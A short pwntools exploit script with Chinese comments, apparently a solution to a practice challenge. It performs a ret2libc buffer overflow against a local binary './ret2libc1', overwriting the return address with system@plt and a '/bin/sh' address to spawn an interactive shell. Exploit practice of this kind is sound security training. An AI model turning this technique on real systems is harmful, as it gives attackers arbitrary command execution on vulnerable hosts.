from pwn import *

# 启动程序
sh = process('./ret2libc1')

# 地址
system_plt = 0x08048460
binsh_addr = 0x08048720

# 构造 payload
payload = flat(
    b'A' * 112,           # 填充偏移
    system_plt,           # 覆盖返回地址，跳到 system 函数
    b'B' * 4,             # system 执行完后的假返回地址（占位）
    binsh_addr            # system 的参数（/bin/sh的地址）
)

sh.sendline(payload)
sh.interactive()
